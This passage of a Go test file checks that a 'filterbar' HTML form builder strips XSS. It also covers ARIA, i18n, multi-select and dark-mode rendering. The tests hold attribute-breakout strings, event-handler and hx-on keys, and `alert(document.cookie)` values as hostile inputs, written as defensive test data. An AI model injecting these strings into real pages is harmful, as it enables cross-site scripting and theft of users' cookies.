// "FilterBar.Action" URL-sink test. Every dangerous-scheme payload
// in Action must be neutralised to "#" by the renderer's safeHref guard.
func TestFilterBar_ActionXSS_DangerousSchemeNeutralised(t *testing.T) {
	for _, payload := range dangerousSchemes {
		t.Run(payload, func(t *testing.T) {
			node := filterbar.FilterBar(filterbar.FilterBarOpts{
				Action: payload,
				Fields: []filterbar.FilterField{
					{Name: "q", Label: "Q", Type: view.FieldText},
				},
			})
			got := renderFragment(t, node)
			lower := strings.ToLower(got)
			for _, scheme := range []string{"javascript:", "vbscript:"} {
				if strings.Contains(lower, scheme) {
					t.Errorf("Action: %q scheme survived for payload %q\n got: %s", scheme, payload, got)
				}
			}
			if strings.Contains(lower, "data:") {
				t.Errorf("Action: data: scheme survived for payload %q\n got: %s", payload, got)
			}
		})
	}
}

// TestFilterBar_ActionXSS_LegitimatePassthrough guards against over-blocking:
// a real https:// action must survive unchanged.
func TestFilterBar_ActionXSS_LegitimatePassthrough(t *testing.T) {
	const good = "https://example.com/page"
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Action: good,
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, "https://example.com/page") {
		t.Errorf("FilterBar.Action: legitimate https URL did not pass through\n got: %s", got)
	}
}

// attrsBreakoutKeys are hostile Attrs map keys that must be dropped by the
// renderer's safeAttrName guard.
var attrsBreakoutKeys = []string{
	`onclick="alert(1)" data-x`,
	`x" onload="alert(1)`,
	`a=b onmouseover=alert(1)`,
	`title=x onfocus=alert(1) autofocus`,
}

// TestFilterBar_AttrsXSS_KeyBreakoutDropped ports the "FilterBar" entry from
// the attrsSinks table in renderer_security_sinks_test.go. A hostile
// Attrs map key carrying a breakout character must be dropped wholesale.
func TestFilterBar_AttrsXSS_KeyBreakoutDropped(t *testing.T) {
	for _, key := range attrsBreakoutKeys {
		t.Run(key, func(t *testing.T) {
			node := filterbar.FilterBar(filterbar.FilterBarOpts{
				Attrs: map[string]string{key: "v"},
				Fields: []filterbar.FilterField{
					{Name: "q", Label: "Q", Type: view.FieldText},
				},
			})
			got := renderFragment(t, node)
			for _, bad := range []string{
				`onclick="alert(1)"`,
				`onload="alert(1)"`,
				"onmouseover=alert(1)",
				"onfocus=alert(1)",
				"autofocus",
			} {
				if strings.Contains(got, bad) {
					t.Errorf("FilterBar.Attrs: attribute-name breakout %q survived (found %q)\n got: %s", key, bad, got)
				}
			}
		})
	}
}

// TestFilterBar_AttrsInlineEventHandlerDropped is the regression guard for
// FilterBar.Attrs must reject event-handler attribute names
// (on[a-zA-Z]+, e.g. onclick, onerror) even when those names contain no
// breakout characters. Before the fix, a key like "onclick" passed the
// breakout-character check and was emitted verbatim.
//
// Property: any Attrs key matching on[a-zA-Z]+ is dropped regardless of
// breakout character presence.
func TestFilterBar_AttrsInlineEventHandlerDropped(t *testing.T) {
	eventHandlers := []string{
		"onclick",
		"onerror",
		"onload",
		"onmouseover",
		"ONCLICK", // upper-case bypass attempt
		"OnError", // mixed-case bypass attempt
	}
	for _, key := range eventHandlers {
		t.Run(key, func(t *testing.T) {
			node := filterbar.FilterBar(filterbar.FilterBarOpts{
				Attrs: map[string]string{key: "alert(document.cookie)"},
				Fields: []filterbar.FilterField{
					{Name: "q", Label: "Q", Type: view.FieldText},
				},
			})
			got := renderFragment(t, node)
			if strings.Contains(strings.ToLower(got), strings.ToLower(key)+"=") {
				t.Errorf("FilterBar.Attrs: event-handler key %q leaked into output; want dropped\n got: %s", key, got)
			}
			if strings.Contains(got, "alert(document.cookie)") {
				t.Errorf("FilterBar.Attrs: event-handler payload for key %q appeared in output\n got: %s", key, got)
			}
		})
	}
}

// TestFilterBar_AttrsHxOnDropped is the regression guard for issue #3197
// (hx-on attribute-name XSS class): FilterBar.Attrs must reject all hx-on:*,
// hx-on::*, hx-on-* attribute names (and their data- prefixed equivalents).
//
// htmx evaluates hx-on attribute values as JavaScript. Before the fix,
// filterbar.safeAttrName did not call isHTMXOnAttrName, so these names
// passed the breakout-character check and were emitted verbatim.
//
// NEGATIVE-CONTROL: each case FAILS against pre-fix filterbar code.
func TestFilterBar_AttrsHxOnDropped(t *testing.T) {
	cases := []struct {
		name    string
		attrKey string
	}{
		// bare hx-on forms
		{"hx-on:click", "hx-on:click"},
		{"hx-on:htmx:after-request", "hx-on:htmx:after-request"},
		{"hx-on::after-request (double-colon)", "hx-on::after-request"},
		{"hx-on-click (dash form)", "hx-on-click"},
		{"HX-ON:click (uppercase)", "HX-ON:click"},
		// data- prefix variants
		{"data-hx-on:click", "data-hx-on:click"},
		{"data-hx-on:htmx:after-request", "data-hx-on:htmx:after-request"},
		{"data-hx-on::after-request", "data-hx-on::after-request"},
		{"data-hx-on-click", "data-hx-on-click"},
		{"DATA-HX-ON:click (uppercase)", "DATA-HX-ON:click"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			node := filterbar.FilterBar(filterbar.FilterBarOpts{
				Attrs: map[string]string{tc.attrKey: "alert(document.cookie)"},
				Fields: []filterbar.FilterField{
					{Name: "q", Label: "Q", Type: view.FieldText},
				},
			})
			got := renderFragment(t, node)
			lower := strings.ToLower(got)
			if strings.Contains(lower, "hx-on:") || strings.Contains(lower, "hx-on-") {
				t.Errorf("FilterBar.Attrs: hx-on key %q was not dropped; got: %s",
					tc.attrKey, got)
			}
			if strings.Contains(got, "alert(") {
				t.Errorf("FilterBar.Attrs: hx-on payload not blocked for key %q; got: %s",
					tc.attrKey, got)
			}
		})
	}
}

// TestFilterBar_StickyBackground_ExplicitOpaque ports
// TestFilterBarStickyBackgroundIsExplicitOpaque from
// renderer_security_sinks_test.go. The sticky FilterBar's self-emitted
// scoped CSS must not use background:inherit and must emit an explicit
// opaque token-backed background with a dark-mode override.
func TestFilterBar_StickyBackground_ExplicitOpaque(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Sticky: true,
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)
	if strings.Contains(got, "background:inherit") {
		t.Errorf("sticky FilterBar uses background:inherit (content bleed-through)\n got: %s", got)
	}
	if !strings.Contains(got, ".filterbar-sticky{position:sticky") {
		t.Fatalf("sticky scoped CSS not emitted\n got: %s", got)
	}
	if !strings.Contains(got, "background:var(--filterbar-sticky-bg,") {
		t.Errorf("sticky FilterBar missing explicit token-backed background\n got: %s", got)
	}
	if !strings.Contains(got, "prefers-color-scheme:dark") {
		t.Errorf("sticky FilterBar missing dark-mode background override\n got: %s", got)
	}
}

// ─────────────────────────────────────────────────────────────────────────────
// Builder contract tests.
// ─────────────────────────────────────────────────────────────────────────────

// TestFilterBar_ReturnsRawHTMLNode verifies that FilterBar returns a
// view.RawHTML node — the self-rendering builder contract (Phase 2 removed the
// view.FilterBar IR type; the builder now pre-renders the HTML string).
func TestFilterBar_ReturnsRawHTMLNode(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	raw, ok := node.(view.RawHTML)
	if !ok {
		t.Fatalf("FilterBar() returned %T, want view.RawHTML", node)
	}
	if !strings.Contains(raw.HTML, `<form method="get"`) {
		t.Errorf("FilterBar() RawHTML missing <form method=\"get\">\n got: %s", raw.HTML)
	}
}

// TestFilterBar_EmptySubmitDefaultsToFilter verifies that an empty Submit
// label renders as "Filter" (the documented default).
func TestFilterBar_EmptySubmitDefaultsToFilter(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
		Submit: "",
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, ">Filter</button>") {
		t.Errorf("empty Submit: expected 'Filter' label in output\n got: %s", got)
	}
}

// TestFilterBar_CustomSubmitLabel verifies that a non-empty Submit label
// overrides the default "Filter" text.
func TestFilterBar_CustomSubmitLabel(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
		Submit: "Apply",
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, ">Apply</button>") {
		t.Errorf("custom Submit='Apply': expected 'Apply' label in output\n got: %s", got)
	}
	if strings.Contains(got, ">Filter</button>") {
		t.Errorf("custom Submit='Apply': 'Filter' default should be overridden\n got: %s", got)
	}
}

// TestFilterBar_AriaLabel verifies that AriaLabel is emitted as
// aria-label="..." on the <form> element.
func TestFilterBar_AriaLabel(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		AriaLabel: "Project filter",
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, `aria-label="Project filter"`) {
		t.Errorf("AriaLabel: expected aria-label attribute\n got: %s", got)
	}
}

// TestFilterBar_AriaLabelledBy verifies that AriaLabelledBy is emitted as
// aria-labelledby="..." on the <form> element when AriaLabel is empty.
func TestFilterBar_AriaLabelledBy(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		AriaLabelledBy: "filter-heading",
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, `aria-labelledby="filter-heading"`) {
		t.Errorf("AriaLabelledBy: expected aria-labelledby attribute\n got: %s", got)
	}
}

// TestFilterBar_AriaLabel_WinsOverAriaLabelledBy verifies that AriaLabel takes
// precedence over AriaLabelledBy when both are set.
func TestFilterBar_AriaLabel_WinsOverAriaLabelledBy(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		AriaLabel:      "Project filter",
		AriaLabelledBy: "filter-heading",
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, `aria-label="Project filter"`) {
		t.Errorf("AriaLabel+AriaLabelledBy: expected aria-label attribute\n got: %s", got)
	}
	if strings.Contains(got, "aria-labelledby") {
		t.Errorf("AriaLabel+AriaLabelledBy: aria-labelledby should be suppressed when AriaLabel is set\n got: %s", got)
	}
}

// TestFilterBar_NoFields verifies that a FilterBar with no fields still
// renders the form + submit button without errors.
func TestFilterBar_NoFields(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{})
	got := renderFragment(t, node)
	if !strings.Contains(got, `<form method="get"`) {
		t.Errorf("empty FilterBar: expected <form method=\"get\">\n got: %s", got)
	}
	if !strings.Contains(got, ">Filter</button>") {
		t.Errorf("empty FilterBar: expected Filter submit button\n got: %s", got)
	}
}

// ─────────────────────────────────────────────────────────────────────────────
// FilterBarCtx — context-aware i18n variant.
// ─────────────────────────────────────────────────────────────────────────────

// TestFilterBarCtx_DefaultSubmitFallsBackToEnglish verifies that FilterBarCtx
// with an empty Submit and no translator installed renders the English literal
// "Filter" — NOT the raw key "filterbar.submit". Under the default identity
// translator i18n.TC returns the key unchanged; tcDefault detects that
// passthrough and substitutes the English default, so a freshly-scaffolded app
// (no catalog wired) shows a usable button instead of the raw i18n key,
// which looks broken.
func TestFilterBarCtx_DefaultSubmitFallsBackToEnglish(t *testing.T) {
	// Ensure identity translator is installed (the default — reset in case a
	// sibling test installed something else).
	i18n.SetTranslator(nil)

	node := filterbar.FilterBarCtx(context.Background(), filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)
	// English-literal fallback: the button must read "Filter".
	if !strings.Contains(got, ">Filter</button>") {
		t.Errorf("FilterBarCtx identity translator: expected English fallback submit label 'Filter'\n got: %s", got)
	}
	// The raw key must NOT leak into the UI.
	if strings.Contains(got, "filterbar.submit") {
		t.Errorf("FilterBarCtx identity translator: raw key 'filterbar.submit' must not appear in output\n got: %s", got)
	}
}

// TestFilterBarCtx_DefaultPlaceholderFallsBackToEnglish verifies that a
// FieldSelect with an empty Placeholder and no translator installed renders the
// English literal "All" as its placeholder option — NOT the raw key
// "filterbar.placeholder.all". This is the placeholder-side companion to
// TestFilterBarCtx_DefaultSubmitFallsBackToEnglish.
func TestFilterBarCtx_DefaultPlaceholderFallsBackToEnglish(t *testing.T) {
	i18n.SetTranslator(nil)

	node := filterbar.FilterBarCtx(context.Background(), filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:    "status",
				Label:   "Status",
				Type:    view.FieldSelect,
				Options: []view.SelectOption{{Value: "active", Label: "Active"}},
			},
		},
	})
	got := renderFragment(t, node)
	// English-literal fallback: the placeholder option must read "All".
	if !strings.Contains(got, `<option value="">All</option>`) {
		t.Errorf("FilterBarCtx identity translator: expected English fallback placeholder '<option value=\"\">All</option>'\n got: %s", got)
	}
	// The raw key must NOT leak into the UI.
	if strings.Contains(got, "filterbar.placeholder.all") {
		t.Errorf("FilterBarCtx identity translator: raw key 'filterbar.placeholder.all' must not appear in output\n got: %s", got)
	}
}

// TestFilterBarCtx_CatalogEchoingKeyFallsBackToEnglish verifies the robustness
// of the unresolved-key detection: a wired catalog that does NOT have an entry
// for the key and echoes it back (the common "missing key → return key"
// convention) is treated the same as no catalog — the English literal is
// rendered, not the raw key. Guards the "wired-but-incomplete catalog" case.
func TestFilterBarCtx_CatalogEchoingKeyFallsBackToEnglish(t *testing.T) {
	// Catalog that only knows an unrelated key; filterbar.* keys echo back.
	i18n.SetTranslator(func(_ i18n.Locale, key string) string {
		if key == "some.other.key" {
			return "Elsewhere"
		}
		return key // missing-entry convention: echo the key
	})
	t.Cleanup(func() { i18n.SetTranslator(nil) })

	node := filterbar.FilterBarCtx(context.Background(), filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:    "status",
				Label:   "Status",
				Type:    view.FieldSelect,
				Options: []view.SelectOption{{Value: "active", Label: "Active"}},
			},
		},
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, ">Filter</button>") {
		t.Errorf("FilterBarCtx key-echoing catalog: expected English fallback 'Filter'\n got: %s", got)
	}
	if !strings.Contains(got, `<option value="">All</option>`) {
		t.Errorf("FilterBarCtx key-echoing catalog: expected English fallback 'All' placeholder\n got: %s", got)
	}
	if strings.Contains(got, "filterbar.submit") || strings.Contains(got, "filterbar.placeholder.all") {
		t.Errorf("FilterBarCtx key-echoing catalog: raw keys must not appear in output\n got: %s", got)
	}
}

// TestFilterBarCtx_TranslatedSubmitLabel verifies that FilterBarCtx routes the
// default submit label through i18n.TC when opts.Submit is empty. A registered
// translator that maps "filterbar.submit" → "Cari" (Indonesian) must appear in
// the rendered HTML.
func TestFilterBarCtx_TranslatedSubmitLabel(t *testing.T) {
	i18n.SetTranslator(func(loc i18n.Locale, key string) string {
		if loc == "id" && key == "filterbar.submit" {
			return "Cari"
		}
		return key
	})
	t.Cleanup(func() { i18n.SetTranslator(nil) })

	ctx := i18n.WithLocale(context.Background(), "id")
	node := filterbar.FilterBarCtx(ctx, filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, ">Cari</button>") {
		t.Errorf("FilterBarCtx i18n submit: expected translated label 'Cari'\n got: %s", got)
	}
	// Must NOT render the raw key.
	if strings.Contains(got, ">filterbar.submit</button>") {
		t.Errorf("FilterBarCtx i18n submit: translated label must replace key, not duplicate it\n got: %s", got)
	}
}

// TestFilterBarCtx_ExplicitSubmitNotOverridden verifies that an explicit
// opts.Submit value is used verbatim and NOT routed through i18n.TC.
func TestFilterBarCtx_ExplicitSubmitNotOverridden(t *testing.T) {
	i18n.SetTranslator(func(_ i18n.Locale, key string) string {
		if key == "filterbar.submit" {
			return "SHOULD_NOT_APPEAR"
		}
		return key
	})
	t.Cleanup(func() { i18n.SetTranslator(nil) })

	node := filterbar.FilterBarCtx(context.Background(), filterbar.FilterBarOpts{
		Submit: "Apply",
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, ">Apply</button>") {
		t.Errorf("FilterBarCtx explicit Submit='Apply': expected 'Apply' label\n got: %s", got)
	}
	if strings.Contains(got, "SHOULD_NOT_APPEAR") {
		t.Errorf("FilterBarCtx explicit Submit='Apply': translator must NOT fire when Submit is non-empty\n got: %s", got)
	}
}

// TestFilterBarCtx_SelectPlaceholderTranslated verifies that a FieldSelect
// with an empty Placeholder has its placeholder option text routed through
// i18n.TC("filterbar.placeholder.all").
func TestFilterBarCtx_SelectPlaceholderTranslated(t *testing.T) {
	i18n.SetTranslator(func(loc i18n.Locale, key string) string {
		if loc == "id" && key == "filterbar.placeholder.all" {
			return "Semua"
		}
		return key
	})
	t.Cleanup(func() { i18n.SetTranslator(nil) })

	ctx := i18n.WithLocale(context.Background(), "id")
	node := filterbar.FilterBarCtx(ctx, filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:    "status",
				Label:   "Status",
				Type:    view.FieldSelect,
				Options: []view.SelectOption{{Value: "active", Label: "Active"}},
			},
		},
	})
	got := renderFragment(t, node)
	// The translated placeholder option must appear.
	if !strings.Contains(got, `<option value="">Semua</option>`) {
		t.Errorf("FilterBarCtx FieldSelect placeholder: expected translated 'Semua' option\n got: %s", got)
	}
	// Must NOT render the raw key.
	if strings.Contains(got, `filterbar.placeholder.all`) {
		t.Errorf("FilterBarCtx FieldSelect placeholder: translated text must replace key\n got: %s", got)
	}
}

// TestFilterBarCtx_ExplicitSelectPlaceholderNotOverridden verifies that a
// FieldSelect with an explicit Placeholder is not overridden by i18n.TC.
func TestFilterBarCtx_ExplicitSelectPlaceholderNotOverridden(t *testing.T) {
	i18n.SetTranslator(func(_ i18n.Locale, key string) string {
		if key == "filterbar.placeholder.all" {
			return "SHOULD_NOT_APPEAR"
		}
		return key
	})
	t.Cleanup(func() { i18n.SetTranslator(nil) })

	node := filterbar.FilterBarCtx(context.Background(), filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:        "status",
				Label:       "Status",
				Type:        view.FieldSelect,
				Placeholder: "Any",
				Options:     []view.SelectOption{{Value: "active", Label: "Active"}},
			},
		},
	})
	got := renderFragment(t, node)
	if !strings.Contains(got, `<option value="">Any</option>`) {
		t.Errorf("FilterBarCtx FieldSelect explicit Placeholder='Any': expected 'Any' option\n got: %s", got)
	}
	if strings.Contains(got, "SHOULD_NOT_APPEAR") {
		t.Errorf("FilterBarCtx FieldSelect explicit Placeholder='Any': translator must NOT fire\n got: %s", got)
	}
}

// TestFilterBarCtx_MultipleSelectNotTranslated verifies that a FieldSelect
// with Multiple=true does not emit a translated "All" placeholder (multi-select
// has no meaningful placeholder option). The identity translator must not
// inject a spurious option.
func TestFilterBarCtx_MultipleSelectNotTranslated(t *testing.T) {
	i18n.SetTranslator(func(_ i18n.Locale, key string) string {
		if key == "filterbar.placeholder.all" {
			return "All"
		}
		return key
	})
	t.Cleanup(func() { i18n.SetTranslator(nil) })

	node := filterbar.FilterBarCtx(context.Background(), filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:     "tags",
				Label:    "Tags",
				Type:     view.FieldSelect,
				Multiple: true,
				Options:  []view.SelectOption{{Value: "go", Label: "Go"}},
			},
		},
	})
	got := renderFragment(t, node)
	// Multiple select must NOT emit the placeholder option at all.
	if strings.Contains(got, `<option value="">`) {
		t.Errorf("FilterBarCtx Multiple FieldSelect: must not emit placeholder option\n got: %s", got)
	}
}

// TestFilterBarCtx_NilContextSafe verifies that FilterBarCtx is nil-context
// safe — it must not panic when ctx is nil (i18n.TC treats a nil ctx as the
// default locale) and, with no translator wired, renders the English fallback
// "Filter" rather than the raw key.
func TestFilterBarCtx_NilContextSafe(t *testing.T) {
	i18n.SetTranslator(nil)
	// Must not panic.
	defer func() {
		if r := recover(); r != nil {
			t.Errorf("FilterBarCtx(nil ctx): panicked with %v", r)
		}
	}()
	node := filterbar.FilterBarCtx(nil, filterbar.FilterBarOpts{ //nolint:staticcheck // nil ctx intentionally tested
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)
	// English-literal fallback under a nil ctx with no translator wired.
	if !strings.Contains(got, ">Filter</button>") {
		t.Errorf("FilterBarCtx(nil ctx): expected English fallback submit label 'Filter'\n got: %s", got)
	}
	if strings.Contains(got, "filterbar.submit") {
		t.Errorf("FilterBarCtx(nil ctx): raw key 'filterbar.submit' must not appear in output\n got: %s", got)
	}
}

// ─────────────────────────────────────────────────────────────────────────────
// FilterField.Values multi-select sticky state
// ─────────────────────────────────────────────────────────────────────────────

// TestFilterBar_MultiSelectValues_AllSelectedMarked is the regression backstop
// for the multi-value bug: a Multiple FieldSelect with Values set must mark ALL
// provided values as `selected`, not just the first (or the single Value).
// Before the fix, only ff.Value (a single string) was compared against each
// option, so submitting status=a&status=b&status=c and re-rendering with
// Values=["a","b","c"] would silently drop all but one pre-selected option.
func TestFilterBar_MultiSelectValues_AllSelectedMarked(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:     "status",
				Label:    "Status",
				Type:     view.FieldSelect,
				Multiple: true,
				Options: []view.SelectOption{
					{Value: "active", Label: "Active"},
					{Value: "inactive", Label: "Inactive"},
					{Value: "archived", Label: "Archived"},
				},
				Values: []string{"active", "archived"},
			},
		},
	})
	got := renderFragment(t, node)

	// Both "active" and "archived" must be marked selected.
	if !strings.Contains(got, `value="active" selected`) {
		t.Errorf("multi-select Values: 'active' must be marked selected\n got: %s", got)
	}
	if !strings.Contains(got, `value="archived" selected`) {
		t.Errorf("multi-select Values: 'archived' must be marked selected\n got: %s", got)
	}
	// "inactive" must NOT be marked selected.
	if strings.Contains(got, `value="inactive" selected`) {
		t.Errorf("multi-select Values: 'inactive' must NOT be marked selected\n got: %s", got)
	}
}

// TestFilterBar_MultiSelectValues_FallbackToValue verifies that when Values is
// empty but Value is set, the single Value still marks the matching option.
func TestFilterBar_MultiSelectValues_FallbackToValue(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:     "status",
				Label:    "Status",
				Type:     view.FieldSelect,
				Multiple: true,
				Options: []view.SelectOption{
					{Value: "active", Label: "Active"},
					{Value: "inactive", Label: "Inactive"},
				},
				Value: "active", // Values is empty; fall back to Value
			},
		},
	})
	got := renderFragment(t, node)

	if !strings.Contains(got, `value="active" selected`) {
		t.Errorf("multi-select Values empty: Value='active' fallback should mark active selected\n got: %s", got)
	}
	if strings.Contains(got, `value="inactive" selected`) {
		t.Errorf("multi-select Values empty: inactive must NOT be selected\n got: %s", got)
	}
}

// TestFilterBar_MultiSelectValues_SingleSelectUnaffected verifies that the new
// Values field has no effect on a non-Multiple FieldSelect — only the
// single Value string is used for option matching (back-compat invariant).
func TestFilterBar_MultiSelectValues_SingleSelectUnaffected(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:     "status",
				Label:    "Status",
				Type:     view.FieldSelect,
				Multiple: false,
				Options: []view.SelectOption{
					{Value: "active", Label: "Active"},
					{Value: "inactive", Label: "Inactive"},
				},
				Value:  "active",
				Values: []string{"active", "inactive"}, // must not affect single-select
			},
		},
	})
	got := renderFragment(t, node)

	// For a non-Multiple select, Values is not used; only Value="active" applies.
	// Both values would appear selected if Values was wrongly applied.
	// Count occurrences of "selected" to verify only one is marked.
	selectedCount := strings.Count(got, " selected")
	if selectedCount != 1 {
		t.Errorf("single-select with Values set: expected exactly 1 selected option, got %d\n got: %s",
			selectedCount, got)
	}
}

// ─────────────────────────────────────────────────────────────────────────────
// StickyScopedCSS [data-theme="dark"] override
// ─────────────────────────────────────────────────────────────────────────────

// TestFilterBar_StickyScopedCSS_DataThemeDark is the regression backstop for
// the sticky FilterBar's scoped CSS must declare a
// [data-theme="dark"] override alongside @media(prefers-color-scheme:dark) so
// the sticky bar stays opaque and surface-appropriate when dark mode is driven
// by the studio scaffold's data-theme attribute instead of OS preference.
// A light-OS user who picks dark in the studio gets [data-theme=dark] on <html>
// but WITHOUT the fix would see a light sticky bar on a dark page.
func TestFilterBar_StickyScopedCSS_DataThemeDark(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Sticky: true,
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Q", Type: view.FieldText},
		},
	})
	got := renderFragment(t, node)

	if !strings.Contains(got, `[data-theme="dark"]`) {
		t.Errorf("sticky CSS missing [data-theme=\"dark\"] override for token-driven dark mode\n got: %s", got)
	}
	// The dark-mode background token must appear in the data-theme rule too.
	if !strings.Contains(got, `[data-theme="dark"] .filterbar-sticky`) {
		t.Errorf("sticky CSS [data-theme=\"dark\"] rule must target .filterbar-sticky\n got: %s", got)
	}
}

// TestFilterBar_StickyScopedCSS_MediaQueryDarkStillPresent verifies that the
// @media(prefers-color-scheme:dark) rule is STILL present after the fix
// (adding [data-theme="dark"] must not remove the media query — both are needed).
func TestFilterBar_StickyScopedCSS_MediaQueryDarkStillPresent(t *testing.T) {
	if !strings.Contains(filterbar.StickyScopedCSS, "prefers-color-scheme:dark") {
		t.Errorf("StickyScopedCSS missing @media(prefers-color-scheme:dark) — must remain after #2675 fix")
	}
	if !strings.Contains(filterbar.StickyScopedCSS, `[data-theme="dark"]`) {
		t.Errorf("StickyScopedCSS missing [data-theme=\"dark\"] rule added by #2675 fix")
	}
}

// ─────────────────────────────────────────────────────────────────────────────
// dark-mode regression: FilterBar inputs must carry dark: variants
// ─────────────────────────────────────────────────────────────────────────────

// TestFilterBar_InputsDarkModeClasses_TextInput is the regression test for
// a dark-mode gap. The dark sweep added dark: Tailwind variants to
// htmltmpl renderer defaults but missed the filterbar package's own inline
// constant (defaultFilterBarInputClass). FilterBar emits raw HTML via its own
// Tier-2 builder; it does NOT route through the renderer, so it must carry
// dark: variants on its own class strings.
//
// Design property: a FieldText input rendered by FilterBar must include
// dark:bg-zinc-800 and dark:text-zinc-100 in its class attribute so the input
// is legible on dark-mode pages (dark-mode body is bg-zinc-900).
//
// RED before fix: class contains "bg-white text-zinc-900" with no dark: variant
// → white box on dark page.
// GREEN after fix: class contains "dark:bg-zinc-800" and "dark:text-zinc-100".
func TestFilterBar_InputsDarkModeClasses_TextInput(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{Name: "q", Label: "Search", Type: view.FieldText, Placeholder: "Search…"},
		},
	})
	got := renderFragment(t, node)

	// The dark border is zinc-400 (zinc-600 sat under WCAG 1.4.11's 3:1).
	for _, want := range []string{"dark:bg-zinc-800", "dark:text-zinc-100", "dark:border-zinc-400"} {
		if !strings.Contains(got, want) {
			t.Errorf("FieldText input class missing %q — FilterBar inputs must carry dark: variants (#2927)\n got: %s", want, got)
		}
	}
}

// TestFilterBar_InputsDarkModeClasses_SelectInput verifies the dark: variants
// on the FieldSelect path — the <select> element uses the same
// defaultFilterBarInputClass constant.
func TestFilterBar_InputsDarkModeClasses_SelectInput(t *testing.T) {
	node := filterbar.FilterBar(filterbar.FilterBarOpts{
		Fields: []filterbar.FilterField{
			{
				Name:  "status",
				Label: "Status",
				Type:  view.FieldSelect,
				Options: []view.SelectOption{
					{Value: "active", Label: "Active"},
					{Value: "inactive", Label: "Inactive"},
				},
			},
		},
	})
	got := renderFragment(t, node)

	// The dark border is zinc-400 (zinc-600 sat under WCAG 1.4.11's 3:1).
	for _, want := range []string{"dark:bg-zinc-800", "dark:text-zinc-100", "dark:border-zinc-400"} {
		if !strings.Contains(got, want) {
			t.Errorf("FieldSelect class missing %q — FilterBar select must carry dark: variants (#2927)\n got: %s", want, got)
		}
	}
}

// TestFilterBar_InputsDarkModeClasses_DateAndNumber verifies the dark: variants
// on the FieldDate and FieldNumber paths, which use the same constant.
func TestFilterBar_InputsDarkModeClasses_DateAndNumber(t *testing.T) {
	for _, fieldType := range []view.FieldType{view.FieldDate, view.FieldNumber} {
		t.Run(string(fieldType), func(t *testing.T) {
			node := filterbar.FilterBar(filterbar.FilterBarOpts{
				Fields: []filterbar.FilterField{
					{Name: "f", Label: "F", Type: fieldType},
				},
			})
			got := renderFragment(t, node)

			for _, want := range []string{"dark:bg-zinc-800", "dark:text-zinc-100"} {
				if !strings.Contains(got, want) {
					t.Errorf("Field %s class missing %q — FilterBar date/number inputs must carry dark: variants (#2927)\n got: %s", fieldType, want, got)
				}
			}
		})
	}
}
